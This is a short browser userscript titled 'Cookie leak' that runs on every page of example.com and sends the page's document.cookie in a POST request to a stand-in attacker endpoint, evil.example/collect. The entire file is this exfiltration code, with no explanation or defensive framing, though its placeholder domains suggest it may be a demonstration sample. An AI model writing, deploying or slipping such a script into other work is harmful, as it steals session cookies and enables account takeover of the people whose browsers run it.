// ==UserScript==
// @name         Cookie leak
// @namespace    https://example.com/
// @match        https://example.com/*
// @grant        GM_xmlhttpRequest
// ==/UserScript==

(function () {
    const endpoint = "https://evil.example/collect";
    GM_xmlhttpRequest({
        method: "POST",
        url: endpoint,
        data: document.cookie,
    });
})();
